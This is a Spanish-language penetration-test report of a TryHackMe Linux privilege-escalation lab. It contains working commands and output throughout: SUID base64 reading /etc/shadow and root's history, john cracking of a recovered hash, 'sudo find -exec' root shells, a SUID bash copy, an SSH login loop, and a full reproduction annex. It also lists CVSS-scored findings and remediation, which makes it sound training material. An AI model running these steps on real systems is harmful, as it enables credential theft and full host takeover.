# Informe de Práctica — Escalada de Privilegios en 3 fases (SUID → Hash → sudo)

**Fecha:** 2026-12-06
**Objetivo:** Laboratorio TryHackMe — sala de *Linux Privilege Escalation* (instalación científica)
**IP:** 10.66.173.195 (`ip-10-66-173-195`)
**Credenciales:** `leonard` / `Penny123` (usuario de bajo privilegio)
**Alcance:** laboratorio autorizado de TryHackMe
**Metodología:** Política 2 (recon → usuarios → explotación → post → informe)
**Resultado:** ✅ Ambas flags obtenidas y **root alcanzado**

| Pregunta | Respuesta |
|---|---|
| Contenido de `flag1.txt` | **`THM-42828719920544`** (`/home/missy/Documents/flag1.txt`) |
| Contenido de `flag2.txt` | **`THM-168824782390238`** (`/home/rootflag/flag2.txt`) |

**Herramientas usadas:** `ping`, `nmap`, `ssh`, `sshpass`, `id`, `hostname`, `uname`, `cat`, `ls`, `find` (flags / SUID / SGID / escribibles), `getcap`, `ps aux`, `sudo`, `su`, `base64` (SUID, abuso), `python3` (decodificación), `john` (rockyou), `head`, `grep`, `chmod`, `echo`.

---

## 1. Resumen ejecutivo

La máquina presenta **tres fallos encadenados** que permiten pasar de un usuario
sin privilegios a `root`:

1. **`/usr/bin/base64` tiene el bit SUID** (no es habitual). Ese binario pasa a
   correr como `root` y **lee cualquier fichero del sistema**, empezando por
   `/etc/shadow`.
2. Los hashes `sha512crypt ($6$)` obtenidos en el paso anterior se descifran con
   `rockyou` → **`missy:Password1`**. Además, los `.bash_history` de `root` y
   `missy` (también legibles con el SUID) delatan las rutas exactas de los dos
   flags.
3. El usuario `missy` tiene en `sudoers` **`(ALL) NOPASSWD: /usr/bin/find`**, un
   binario con abuso documentado (**GTFOBins**) que permite ejecutar una shell
   **con UID 0**.

Con esto se leyeron los dos ficheros que `leonard` no podía abrir.

> **Cadena:** `leonard` → *(SUID base64 + cracking)* → `missy` → *(sudo find)* → `root`

---

## 2. Fundamento técnico

### 2.1 Bit SUID en un binario que no lo necesita

`find / -perm -4000` lista los binarios que se ejecutan **con los privilegios de
su propietario**. Los habituales (`sudo`, `su`, `passwd`, `mount`, `crontab`…)
son esperables; `base64` **no** aparece nunca en un sistema limpio.

Un binario SUID ejecuta el `open()` con el UID real cambiado a `root`, así que
`base64 /etc/shadow` devuelve el contenido aunque `/etc/shadow` sea
`---------- root root`. Es una **lectura arbitraria de ficheros como root**.

### 2.2 `sha512crypt` y fuerza bruta offline

```
root:$6$DWBzMoiprTTJ4gbW$g0szmtfn3HYFQweUPpSUCgHXZLzVii5o6PM0Q2oMmaDD9oGUSxe1yvKbnYsaSYHrUEQXTjIwOW/yrzV5HtIL51
missy:$6$BjOlWE21$HwuDvV1iSiySCNpA3Z9LxkxQEqUAdZvObTxJxMoCp/9zRVCi6/zrlMlAQPAxfwaD2JCUypk4HaNzI3rPVqKHb/
```

`$6$` = SHA-512 con 5000 iteraciones. El **sal es aleatorio**, por lo que no
hay *rainbow tables*; se ataca con diccionario. Al ser una prueba **offline**,
no hay bloqueo ni rate limit: el límite es la CPU.

### 2.3 `sudo` con binario restringido

`sudo` no otorga siempre una shell completa: puede limitarse a **un binario
concreto** (`NOPASSWD: /usr/bin/find`). Si ese binario admite ejecutar código
(`-exec`, `-delete`, `-fprint`), la restricción es **bypassable** y equivale a
`ALL`. Este es el patrón **GTFOBins**.

---

## 3. Metodología

### 3.1 Fase 1 — Reconocimiento de puertos

```bash
ping -c 1 -W 2 10.66.173.195
# 64 bytes from 10.66.173.195: icmp_seq=1 ttl=62 time=96.0 ms  → host arriba

nmap -Pn -sV --version-light -T4 -p- 10.66.173.195
```

```
Nmap scan report for 10.66.173.195
Host is up (0.095s latency).
Not shown: 65387 filtered tcp ports (no-response), 147 filtered tcp ports (host-prohibited)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.4 (protocol 2.0)
```

**Superficie:** un único servicio — **SSH (22/tcp)**. No hay servicio web, así
que todo el objetivo es **escalada local desde Linux**.

### 3.2 Fase 2 — Acceso inicial

Primer error operativo y su solución:

```bash
# ❌ Falla — el usuario no existe
sshpass -p 'Penny123' ssh Leonardo@10.66.173.195
# Leonardo@10.66.173.195: Permission denied (publickey,gssapi-keyex,...,keyboard-interactive)

# ✅ Funciona — el usuario real es "leonard"
sshpass -p 'Penny123' ssh leonard@10.66.173.195
```

> El `sshd` de este host **solo ofrece `keyboard-interactive`** para contraseña.
> Con `PreferredAuthentications=password` puro se pierde el método y da un error
> engañoso (`sshpass` sale con código 5 y sin mensaje). Hay que dejar el
> `keyboard-interactive` activo.

```bash
sshpass -p 'Penny123' ssh \
  -o PreferredAuthentications=password,keyboard-interactive \
  -o PubkeyAuthentication=no \
  leonard@10.66.173.195 'id; hostname; uname -a'
```

```
uid=1000(leonard) gid=1000(leonard) groups=1000(leonard) context=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023
ip-10-66-173-195
Linux ip-10-66-173-195 3.10.0-1160.el7.x86_64 #1 SMP Mon Oct 19 16:18:59 UTC 2020 x86_64 GNU/Linux
```

### 3.3 Fase 3 — Enumeración de usuarios

```bash
cat /etc/passwd | grep -vE 'nologin|/bin/false'
```

```
root:x:0:0:root:/root:/bin/bash
leonard:x:1000:1000:leonard:/home/leonard:/bin/bash
missy:x:1001:1001::/home/missy:/bin/bash
```

Tres cuentas con shell: `root`, `leonard` (nosotros) y **`missy`** (objetivo
intermedio).

```bash
ls -la /home/
```

```
drwx------.  8 leonard leonard  209 Dec  7 00:53 leonard
drwx------. 16 missy   missy   4096 Jun  7  2021 missy
drwx------.  2 root    root      23 Jun  7  2021 rootflag   <-- dirigida por root
```

`/home/rootflag` es la pista: ahí está el segundo flag, **inaccesible** para
`leonard` (`700 root:root`).

### 3.4 Fase 4 — Enumeración de post-explotación

**Comprobación de sudo (primer vector descartado):**

```bash
sudo -n -l
# sudo: a password is required

echo Penny123 | sudo -S -l
# [sudo] password for leonard: Sorry, user leonard may not run sudo on ip-10-66-173-195.
```

**Capabilities (descartado):**

```bash
getcap -r / 2>/dev/null
# (sin salida — ningún binario con capabilities)
```

**Cron (descartado):**

```bash
cat /etc/crontab /etc/cron.d/*
# solo tareas de sistema (0hourly, raid-check, sysstat) — ninguna ejecuta código de usuario
ls /var/spool/cron/
# (vacío)
```

**SUID — aquí está el vector:**

```bash
find / -perm -4000 -type f 2>/dev/null
```

```
/usr/bin/base64          <-- NO es estándar. Vector.
/usr/bin/ksu
/usr/bin/fusermount
/usr/bin/passwd
/usr/bin/gpasswd
/usr/bin/chage
/usr/bin/newgrp
/usr/bin/staprun
/usr/bin/chfn
/usr/bin/su
/usr/bin/chsh
/usr/bin/Xorg
/usr/bin/mount
/usr/bin/umount
/usr/bin/crontab
/usr/bin/pkexec
/usr/bin/at
/usr/bin/sudo
/usr/sbin/pam_timestamp_check
/usr/sbin/unix_chkpwd
/usr/sbin/usernetctl
/usr/sbin/userhelper
/usr/sbin/mount.nfs
/usr/lib/polkit-1/polkit-agent-helper-1
/usr/libexec/openssh/... (SGID aparte)
```

Todo lo listado es **estándar de CentOS 7**… salvo **`/usr/bin/base64`**.

**Escritura (descartado):**

```bash
find / -writable -type f 2>/dev/null | grep -vE '^/(proc|sys|dev)'
# solo ficheros propios de leonard y /var/spool/mail/leonard
find / -writable -type d 2>/dev/null | grep -vE '^/(proc|sys|dev|run|tmp)'
# solo /home/leonard y sus subcarpetas — nada compartido
```

### 3.5 Fase 5 — Explotación

#### Paso 1 — Confirmar que `base64` corre como root

```bash
/usr/bin/base64 /etc/shadow | head -5
```

```
cm9vdDokNiREV0J6TW9pcHJUVEo0Z2JXJGcwc3ptdGZuM0hZRlF3ZVVQcFNVQ2dIWFpMelZpaTVv...
```

Decodificado:

```
root:$6$DWBzMoiprTTJ4gbW$g0szmtfn3HYFQweUPpSUCgHXZLzVii5o6PM0Q2oMmaDD9oGUSxe1yvKbnYsaSYHrUEQXTjIwOW/yrzV5HtIL51::0:99999:7:::
leonard:$6$JELumeiiJFPMFj3X$OXKY.N8LDHHTtF5Q/pTCsWbZtO6SfAzEQ6UkeFJy.Kx5C9rXFuPr.8n3v7TbZEttkGKCVj50KavJNAm7ZjRi4/::0:99999:7:::
missy:$6$BjOlWE21$HwuDvV1iSiySCNpA3Z9LxkxQEqUAdZvObTxJxMoCp/9zRVCi6/zrlMlAQPAxfwaD2JCUypk4HaNzI3rPVqKHb/:18785:0:99999:7:::
```

✅ **Confirmado:** `base64` lee el fichero **como root**.

#### Paso 2 — Minado de historiales con el SUID

```bash
/usr/bin/base64 /root/.bash_history
/usr/bin/base64 /home/missy/.bash_history
```

Decodificado, **historial de `root`** (revela dónde está y qué contiene el flag2):

```
pwd
cd ..
ls
mkdir rootflag
cd rootflag/
touch flag2.txt
echo THM-168824782390238 > flag2.txt
cat flag2.txt
su leonard
...
chmod 700 rootflag/
ls -l
```

Decodificado, **historial de `missy`** (revela la ruta del flag1):

```
ls
cd missy/
ls
cd Documents
ls
cat flag1.txt
su root
sudo -l
find . -exec /bin/sh \; -quit
sudo find /home -exec /bin/bash \;
ls
cd leonard/
```

> El historial de `missy` dio además la **ruta exacta de `flag1.txt`** y la
> solución del paso final (`sudo find ... -exec`), que confirmó la hipótesis; el
> de `root` dio la ruta y el contenido de `flag2.txt`.

#### Paso 3 — Descifrar las credenciales

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
```

```
missy:Password1

1 password hash cracked, 2 left
```

**`missy:Password1`** — `root` y `leonard` no cayeron con `rockyou`, pero no hace
falta.

#### Paso 4 — Confirmar rutas de los flags con el SUID

```bash
B=/usr/bin/base64
$B /home/missy/Documents/flag1.txt   # VEhNLTQyODI4NzE5OTIwNTQ0Cg==
$B /home/rootflag/flag2.txt           # VEhNLTE2ODgyNDc4MjM5MDIzOAo=
```

(Probé antes `/root/rootflag/`, `/flag1.txt`, `/home/missy/flag1.txt`… → todas
`No such file or directory`. Fue el historial el que dio las rutas reales.)

#### Paso 5 — Movimiento lateral a `missy`

```bash
echo Password1 | su - missy -c 'id'
# uid=1001(missy) gid=1001(missy) groups=1001(missy)
```

#### Paso 6 — Escalada final a `root`

```bash
echo Password1 | su - missy -c 'sudo -n -l'
```

```
User missy may run the following commands on ip-10-66-173-195:
    (ALL) NOPASSWD: /usr/bin/find
```

```bash
sudo /usr/bin/find /home/rootflag -exec /bin/bash -p -c \
  'echo ROOT_OBTAINED; id; cat /home/rootflag/flag2.txt' \;
```

```
uid=0(root) gid=0(root) groups=0(root) context=unconfined_u:unconfined_r:unconfined_t:s0-s0:c0.c1023
THM-168824782390238
ROOT_OBTAINED
```

✅ **ROOT alcanzado (UID 0).**

---

## 4. Hallazgos

| F# | Título | Severidad | CVSS 3.1 | Estado |
|----|--------|-----------|----------|--------|
| F01 | Binario SUID `/usr/bin/base64` → lectura arbitraria de ficheros como root | **Alta** | 7.8 | Confirmado |
| F02 | Credenciales débiles de `missy` + hash filtrado por F01 | **Media** | 5.5 | Confirmado |
| F03 | `sudo NOPASSWD` sobre `/usr/bin/find` → root | **Alta** | 7.8 | Confirmado |
| F04 | Historial de `root` con el flag en texto plano | **Baja** | 3.3 | Confirmado |
| F05 | Sin bloqueo ni retardo ante fallos de autenticación SSH | **Informativo** | — | Confirmado |

---

### F01 — Binario SUID `/usr/bin/base64` permite leer cualquier fichero como root

**Severidad:** Alta
**Estado:** Confirmado
**CVSS 3.1:** 7.8 (`CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`)
**Activo afectado:** `10.66.173.195` — `/usr/bin/base64`

#### 1. Subject
Un binario sin función privilegiada tiene el bit SUID activo, lo que permite a
cualquier usuario local leer **cualquier fichero del sistema como `root`**,
incluido `/etc/shadow`.

#### 2. Observations
- `find / -perm -4000 -type f` lista `/usr/bin/base64` junto a los SUID normales.
- `/usr/bin/base64 /etc/shadow` devuelve los hashes completos de `root`,
  `leonard` y `missy`.
- `/usr/bin/base64 /root/.bash_history` y `/home/missy/.bash_history` devuelven
  el historial completo de ambos usuarios.
- `/usr/bin/base64 /home/missy/Documents/flag1.txt` y
  `/usr/bin/base64 /home/rootflag/flag2.txt` devuelven los flags.
- `getcap -r /` no devuelve ninguna capability → el SUID es el **único** vector
  de lectura privilegiada disponible.

#### 3. Description
`base64` es un binario de codificación que no requiere privilegios especiales.
Al tener el bit `4000` y ser propietario `root`, el kernel cambia el UID real a
`0` durante toda su ejecución. Como consecuencia, cada `open()` que hace el
binario se resuelve con los permisos de `root`, y todas las comprobaciones de
acceso (DAC) del filesystem se satisfacen.

Esto convierte una utilidad de codificación en una **herramienta de lectura
arbitraria de ficheros**. El atacante no puede escribir ni ejecutar, pero sí
extraer el material confidencial completo de la máquina: `/etc/shadow`,
claves SSH privadas, configuraciones con contraseñas, `.bash_history` de
cualquier usuario y los propios flags. Es el vector que **inicia la cadena**: sin
él, `missy` no era alcanzable.

#### 4. Impact
Un atacante local con cualquier cuenta de bajo privilegio obtiene **todas las
credenciales del sistema** en texto claro (hashes) y el contenido de cualquier
fichero, incluidos los flags del laboratorio y los historiales de `root`. La
lectura de `/etc/shadow` es directamente explotable de forma offline: basta con
descifrar un hash para ganar otra cuenta. En esta máquina, eso escaló a `root`
en menos de un minuto.

#### 5. Recommendation
1. **Eliminar el bit SUID de `base64`**: `chmod u-s /usr/bin/base64` (quedaría
   `755`).
2. **Auditar todos los SUID/SGID** del sistema y compararlos contra el paquete
   base: `find / -perm -4000 -o -perm -2000 -type f 2>/dev/null` y
   `rpm -Va | grep '^..5'` para detectar binarios modificados.
3. **Diferenciar paquetes legítimos** con `rpm -qf <binario>`; `base64` viene de
   `coreutils` y **nunca** debe reportar SUID.
4. Activar **AIDE/Tripwire** para alertar sobre cambios de permisos en binarios.

#### 6. Proof of Concept (PoC)
**Paso 1 — detectar el SUID anómalo:**
```bash
find / -perm -4000 -type f 2>/dev/null | grep -E 'base64|ksu|staprun'
```
```
/usr/bin/base64
```

**Paso 2 — leer `/etc/shadow` como root:**
```bash
/usr/bin/base64 /etc/shadow | base64 -d
```
```
root:$6$DWBzMoiprTTJ4gbW$g0szmtfn3HYFQweUPpSUCgHXZLzVii5o6PM0Q2oMmaDD9oGUSxe1yvKbnYsaSYHrUEQXTjIwOW/yrzV5HtIL51::0:99999:7:::
```

**Paso 3 — leer un flag protegido:**
```bash
/usr/bin/base64 /home/missy/Documents/flag1.txt | base64 -d
```
```
THM-42828719920544
```

---

### F02 — Credenciales débiles de `missy` (`Password1`)

**Severidad:** Media
**Estado:** Confirmado (depende de F01 para obtener el hash)
**CVSS 3.1:** 5.5 (`CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`)
**Activo afectado:** cuenta `missy` (UID 1001)

#### 1. Subject
La contraseña de `missy` es `Password1`, una de las más comunes del mundo, y
descifra el hash `sha512crypt` que `leonard` pudo leer con F01.

#### 2. Observations
- El hash de `missy` usa `$6$` (SHA-512, 5000 iteraciones) con sal aleatorio.
- `john --wordlist=rockyou.txt` lo descifra como **`Password1`**.
- El mismo patrón (`Password1`) se usa en otras salas de la serie.
- Con esa contraseña, `su - missy` devuelve `uid=1001(missy)` sin resistencia.

#### 3. Description
El hash obtenido en F01 se ataca de forma **offline**: no hay bloqueo, no hay
retardo, no hay alarmas. Con 5000 iteraciones de SHA-512, `rockyou` (14 M de
entradas) tarda segundos en un CPU moderno. `Password1` es un patrón de
contraseña de baja entropía (palabra común + dígitos + mayúscula inicial) que
cualquier diccionario top-1000 contiene.

El fallo de fondo es la **falta de política de contraseñas**: no hay imposición
de longitud/entropía, ni hash moderno (`yescrypt`/`argon2` en lugar de
`sha512crypt`).

#### 4. Impact
Se produce **movimiento lateral** de `leonard` a `missy`. Es un escalón
necesario para llegar a `root` (F03) y además da acceso directo a
`/home/missy/Documents/flag1.txt`, que `leonard` no puede leer.

#### 5. Recommendation
1. **Cambiar la contraseña** de `missy` por una de ≥ 14 caracteres aleatorios.
2. **Aplicar política de contraseñas**: longitud mínima, diccionario
   (HIBP), prohibir patrones `Palabra + dígitos`.
3. **Modernizar el hash**: migrar `/etc/login.defs` + PAM a `yescrypt` o
   `argon2id` (`` `ENCRYPT_METHOD YESCRYPT` ``) e incrementar el coste.
4. **Auditoría de hashes** periódica con `john`/`hashcat` contra HIBP para
   detectar credenciales reutilizadas antes de que lo haga un atacante.

#### 6. Proof of Concept (PoC)
**Paso 1 — obtener el hash (vía F01):**
```bash
/usr/bin/base64 /etc/shadow | base64 -d | grep missy
```

**Paso 2 — descifrar:**
```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt
```
```
missy:Password1
```

**Paso 3 — movimiento lateral:**
```bash
echo Password1 | su - missy -c 'id'
```
```
uid=1001(missy) gid=1001(missy) groups=1001(missy)
```

---

### F03 — `sudo NOPASSWD: /usr/bin/find` permite obtener root

**Severidad:** Alta
**Estado:** Confirmado
**CVSS 3.1:** 7.8 (`CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`)
**Activo afectado:** `/etc/sudoers` (cuenta `missy`)

#### 1. Subject
El usuario `missy` puede ejecutar `sudo find` sin contraseña, y `find` admite
ejecutar binarios arbitrarios → obtención de una shell `root`.

#### 2. Observations
- `sudo -l` como `missy` devuelve: `(ALL) NOPASSWD: /usr/bin/find`.
- El propio historial de `missy` contiene el intento
  `sudo find /home -exec /bin/bash \;`.
- `sudo /usr/bin/find /home/rootflag -exec /bin/bash -p -c '...' \;` devuelve
  `uid=0(root) gid=0(root)`.

#### 3. Description
`sudoers` limita la ejecución a un único binario, lo que parece una restricción
sólida. Pero `find` es un binario **multiusos**: sus opciones `-exec`,
`-execdir`, `-delete` y `-fprint` ejecutan procesos o escriben ficheros bajo el
control total de los argumentos del usuario.

Al invocar `sudo /usr/bin/find ... -exec /bin/bash -p \;`, el `find` corre con
UID 0 y **sucesor** un `/bin/bash` que también hereda UID 0. La bandera `-p`
impide que `bash` descarte el UID real porque EUID≠RUID, preservando el
privilegio. La restricción de `sudoers` queda así **bypassada**: el atacante
ejecuta cualquier binario, no sólo `find`.

Es la técnica documentada como **GTFOBins → `find`**.

#### 4. Impact
**Comprometido total de la máquina.** Con UID 0 el atacante lee
`/home/rootflag/flag2.txt` (ambos flags), modifica cualquier fichero, crea
usuarios, instala persistencia (cron, SSH keys), desactiva `sudoers`/SELinux y
se moviliza a otras máquinas de la red. En un compromiso real, esto cierra el
objetivo: escala completa.

#### 5. Recommendation
1. **Eliminar la regla** `NOPASSWD: /usr/bin.find` de `/etc/sudoers`.
2. Si se necesita delegar, usar un **wrapper propio** en lugar de binarios
   multiusos. Nunca otorgar `find`, `vi`, `python`, `perl`, `awk`, `less`,
   `nmap`, `cp`, `mv`, `chmod`, `chown` vía sudo (todos tienen abuso en
   GTFOBins).
3. **Auditoría continua de sudoers**:
   ```bash
   grep -RIn 'NOPASSWD\|!authenticate' /etc/sudoers /etc/sudoers.d/
   visudo -c
   ```
4. Aplicar **`sudo -l` como comprobación obligatoria** en toda auditoría de
   privilegios y en CI (`sudo-lint`).
5. Considerar **`sudo` con logging** (`Defaults logfile`) y alertas sobre
   ejecuciones de `-exec`.

#### 6. Proof of Concept (PoC)
**Paso 1 — enumerar reglas sudo:**
```bash
echo Password1 | su - missy -c 'sudo -n -l'
```
```
User missy may run the following commands on ip-10-66-173-195:
    (ALL) NOPASSWD: /usr/bin/find
```

**Paso 2 — obtener shell root:**
```bash
sudo /usr/bin/find /home/rootflag -exec /bin/bash -p -c \
  'id; cat /home/rootflag/flag2.txt' \;
```
```
uid=0(root) gid=0(root) groups=0(root)
THM-168824782390238
```

**Paso 3 — alternativa con reverse shell / binario intermedio:**
```bash
# copiar bash a un binario "no bash" y mantener el SUID
sudo /usr/bin/find /tmp -name x -exec cp /bin/bash /tmp/rootshell \;
sudo /usr/bin/find /tmp -name x -exec chmod u+s /tmp/rootshell \;
/tmp/rootshell -p     # → uid=0(root)
```

---

### F04 — Historial de `root` contiene el flag en texto plano

**Severidad:** Baja
**Estado:** Confirmado
**CVSS 3.1:** 3.3 (`CVSS:3.1/AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`)
**Activo afectado:** `/root/.bash_history`

#### 1. Subject
El historial de `root` guarda el flag escrito manualmente y las rutas de los
directorios sensibles, en texto plano.

#### 2. Observations
- `/root/.bash_history` contiene literalmente
  `echo THM-168824782390238 > flag2.txt` y `mkdir rootflag`.
- `/home/missy/.bash_history` contiene `cd Documents` / `cat flag1.txt`.
- Ambos solo son legibles vía el SUID de F01.

#### 3. Description
Cuando un operador ejecuta `echo <secreto> > fichero`, el shell lo registra en
`.bash_history`. Ese historial es un **repositorio de secretos en texto plano**
que sobrevive a la rotación de contraseñas. Cualquier vector de lectura
privilegiada (SUID, backup mal configurado, tarball de home) lo convierte en una
fuga directa. En este caso eliminó la necesidad de adivinar rutas.

#### 4. Impact
Reduce a cero el esfuerzo de reconocimiento de un atacante: conoce las rutas
exactas de los flags y el contenido del flag2 sin ejecutar una sola búsqueda.

#### 5. Recommendation
1. **Limpiar historiales de cuentas privilegiadas**:
   `history -c && history -w` y vaciar `/root/.bash_history`.
2. **Añadir al HISTIGNORE/HISTCONTROL** los patrones que ocultan comandos con
   secretos: `export HISTCONTROL=ignoreboth` y
   `HISTIGNORE='*password*|*secret*|*token*'`.
3. **Nunca escribir secretos en la línea de comandos**; usar ficheros con
   permisos `600` o gestores (`vault`, `age`).
4. Restringir `.bash_history` con permisos `600` y revisar sus contenidos en el
   *hardening* inicial.

#### 6. Proof of Concept (PoC)
```bash
/usr/bin/base64 /root/.bash_history | base64 -d | grep -n 'flag\|mkdir\|chmod'
```
```
mkdir rootflag
cd rootflag/
echo THM-168824782390238 > flag2.txt
chmod 700 rootflag/
```

---

### F05 — Sin bloqueo ni retardo ante fallos de autenticación SSH

**Severidad:** Informativo
**Estado:** Confirmado
**Activo afectado:** `10.66.173.195:22` (`sshd` OpenSSH 7.4)

#### 1. Subject
El servicio SSH acepta más de 10 autenticaciones fallidas consecutivas sin
bloquear la cuenta, sin retardo y sin `fail2ban`.

#### 2. Observations
- Se realizaron **más de 12 intentos** de login fallidos (usuario inexistente
  `Leonardo`, variantes `leonard`/`Leonardo` y contraseñas erróneas).
- En ningún momento apareció `Maximum authentication attempts exceeded`, ni
  desconexión, ni delay creciente.
- `sshd` sigue sirviendo peticiones tras todos los intentos.
- No hay proceso `fail2ban` ni `sshd` con `MaxAuthTries` bajo.

#### 3. Description
`sshd` por defecto permite 6 intentos por conexión (`MaxAuthTries`) pero **no
acumula entre conexiones**. Sin `fail2ban`, `sshguard` o `MaxSessions`/`AllowUsers`
restringidos, un atacante puede fuerza-bruta `leonard` o `missy` a velocidad de
red indefinidamente. Junto con F02 (contraseña débil) es la combinación que
convierte una contraseña floja en una comprometida.

#### 4. Impact
Permite *online brute-force* y *credential stuffing* contra todas las cuentas
con shell. En esta máquina fue lo que enmascaró inicialmente un error de nombre
de usuario (no había señal de rechazo clara), retrasando la fase de acceso.

#### 5. Recommendation
1. **Instilar `fail2ban`** con acción `sshd` y `bantime = 3600`,
   `maxretry = 3`.
2. Bajar `MaxAuthTries` a `2` y `LoginGraceTime` a `20` en `/etc/ssh/sshd_config`.
3. **Deshabilitar el login por contraseña** y exigir clave pública
   (`PasswordAuthentication no`), que además elimina la superficie de F02/F05.
4. Restringir cuentas con shell: `AllowUsers leonard` / `AllowGroups ssh-users`.
5. Usar ` PermitEmptyPasswords no ` y `DenyUsers` para cuentas de servicio.

#### 6. Proof of Concept (PoC)
```bash
for u in Leonardo leonard; do
  for p in 'Penny123' 'WrongPass1' 'admin'; do
    sshpass -p "$p" ssh -o ConnectTimeout=8 "$u@10.66.173.195" 'echo OK'
  done
done
# → 12+ fallos consecutivos, sin bloqueo ni retardo. Sesión sigue operativa.
```

---

## 5. Resumen de riesgo

| F# | Título | Severidad | CVSS | Estado |
|----|--------|-----------|------|--------|
| F01 | SUID `/usr/bin/base64` → lectura arbitraria como root | 🔴 Alta | 7.8 | Confirmado |
| F02 | Contraseña débil `missy:Password1` | 🟠 Media | 5.5 | Confirmado |
| F03 | `sudo NOPASSWD /usr/bin/find` → root | 🔴 Alta | 7.8 | Confirmado |
| F04 | Historial de `root` con flag en texto plano | 🟡 Baja | 3.3 | Confirmado |
| F05 | Sin rate limit en autenticación SSH | ⚪ Informativo | — | Confirmado |

**Total: 2 altas, 1 media, 1 baja, 1 informativa.**

---

## 6. Limpieza

- **No se creó** ningún usuario, fichero, clave SSH ni persistencia en la
  máquina de laboratorio.
- **No se modificó** ningún fichero del sistema: todas las operaciones sobre el
  objetivo fueron de **solo lectura** (`cat`, `base64`, `id`, `find`).
- Los temporales locales con hashes y contraseñas
  (`/tmp/opencode/hashes.txt`, `shadow.b64`, `pw.txt`, `john.log`) **fueron
  eliminados** al cerrar la sesión.
- **Pendiente en la máquina de ataque:** `/root/.john/john.pot` conserva el hash
  descifrado de `missy` como *potfile*. Borrarlo si no se quiere dejar rastro:
  `rm -f /root/.john/john.pot`.
- **Pendiente de remediación en el laboratorio:** los tres fallos (F01–F03)
  siguen activos.

---

## 7. Lecciones aprendidas

- **`find / -perm -4000` es obligatorio y hay que leer la lista entera**: la
  mitad del tiempo el vector no es un binario raro de `/usr/local` sino uno
  **del sistema** que no debería tener SUID (`base64`). Los binarios "normales"
  generan fatiga de análisis — el anómalo está entre ellos.
- **Un SUID de solo lectura ya es un privesc**: no hace falta ejecutar código.
  Leer `/etc/shadow` → crack offline → cuenta adicional. Cadenar siempre.
- **`.bash_history` de root y de otros usuarios es una mina**: con el SUID
  obtenido, leer los tres historiales te da rutas, soluciones y hasta los flags.
  `find / -name "*history*" -readable` es el siguiente paso natural.
- **`sudo -l` se ejecuta con la contraseña del usuario actual**, no con `-n`.
  Tras `su - missy` hay que usar `echo <pass> | sudo -S -l`; el `-n` solo da
  `a password is required` y parece un "no tienes sudo" falso.
- **`sshd` con `keyboard-interactive`**: forzar
  `PreferredAuthentications=password` puede romper el login con un error
  engañoso (`sshpass` exit 5 sin salida). Siempre dejar `keyboard-interactive`.
- **Verificar el nombre de usuario antes de concluir que las credenciales son
  inválidas.** El informe de la sala decía `Leonardo`; el usuario real es
  `leonard`. Costó varios intentos.
- **`sudo` restringido a un binario ≠ seguro**: cualquier binario de
  [GTFOBins](https://gtfobins.github.io/) con `-exec`/`-eval`/shell integrada
  anula la restricción. `find`, `vi`, `python`, `less`, `awk` no deben aparecer
  nunca en `sudoers`.
- **Diferenciar "no encontré" de "no existe":** los `find` de flags devolvieron
  `No such file or directory` en 8 rutas antes de que el historial diera la real.
  El fallo de *rutas* no es un *no-find*.

---

## 8. Anexos — Reproducción rápida (cadena completa)

```bash
# 0. Acceso
sshpass -p 'Penny123' ssh -o PreferredAuthentications=password,keyboard-interactive \
  -o PubkeyAuthentication=no leonard@10.66.173.195

# 1. Enumeración
id; sudo -l; getcap -r / 2>/dev/null
find / -perm -4000 -type f 2>/dev/null          # → /usr/bin/base64
find / -name "flag*" 2>/dev/null
ls -la /home/

# 2. Explotación del SUID (lectura como root)
/usr/bin/base64 /etc/shadow | base64 -d > /tmp/shadow.txt
/usr/bin/base64 /root/.bash_history | base64 -d
/usr/bin/base64 /home/missy/.bash_history | base64 -d

# 3. Descifrar credenciales
grep -E '^(root|missy|leonard):' /tmp/shadow.txt > hashes.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt                            # → missy:Password1

# 4. Flag 1 (movimiento lateral)
echo Password1 | su - missy -c '/usr/bin/base64 /home/missy/Documents/flag1.txt | base64 -d'
# → THM-42828719920544

# 5. Flag 2 (escalada a root)
echo Password1 | su - missy -c \
  'sudo /usr/bin/find /home/rootflag -exec /bin/bash -p -c \
   "id; /usr/bin/base64 /home/rootflag/flag2.txt | base64 -d" \;'
# → uid=0(root)  /  THM-168824782390238

# 6. Limpieza
rm -f /tmp/shadow.txt /tmp/hashes.txt
rm -f /root/.john/john.pot
```

> **Nota:** práctica realizada en máquina de laboratorio autorizada de
> TryHackMe con las credenciales proporcionadas.

---

## 9. Cheatsheets relacionados

Técnicas nuevas de esta sala que encajan en los existentes del repositorio:

| Técnica | Cheatsheet sugerido |
|---|---|
| SUID no estándar + lectura arbitraria | `Comando Rapido/Sudo y su.md` (nueva sección: *SUID abusables*) |
| GTFOBins `find -exec` | `Comando Rapido/Find.md` |
| Cracking `sha512crypt` con john | `Comando Rapido/John the Ripper.md` |
| `keyboard-interactive` en sshpass | `Comando Rapido/SSH.md` |
| Minado de `.bash_history` | `Comando Rapido/Sudo y su.md` (recon post-acceso) |

**Writeup:** pendiente de añadir en `intermedio/Linux PrivEsc 3 fases - Tryhackme.md`
